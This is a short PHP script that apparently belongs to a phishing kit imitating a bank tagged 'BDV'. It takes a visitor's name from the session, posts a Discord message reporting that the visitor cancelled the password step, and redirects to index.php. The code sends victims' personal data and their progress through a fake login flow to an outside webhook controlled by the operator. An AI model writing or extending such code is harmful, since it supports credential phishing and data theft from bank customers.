<?php
// Iniciar sesión para acceder a las variables de sesión
session_start();

// Incluir la configuración
include('config.php');

// Verifica si el nombre está almacenado en la sesión, si no, usa 'Desconocido'
$nombre = isset($_SESSION['nombre']) ? $_SESSION['nombre'] : 'Desconocido';

// Mensaje que será enviado a Discord
$message = "BDV\n👤Nombre: " . $nombre . "\nCancelo proceso de CONTRASEÑA. 🚫🔒🚫🔒🚫🔒";

// Enviar el mensaje a Discord usando Webhook
$json_data = json_encode([
    "content" => $message
], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

$ch = curl_init(DISCORD_WEBHOOK_URL);
curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-type: application/json'));
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$response = curl_exec($ch);
curl_close($ch);

// Redirige después de enviar el mensaje
header('Location: index.php');
exit();
?>
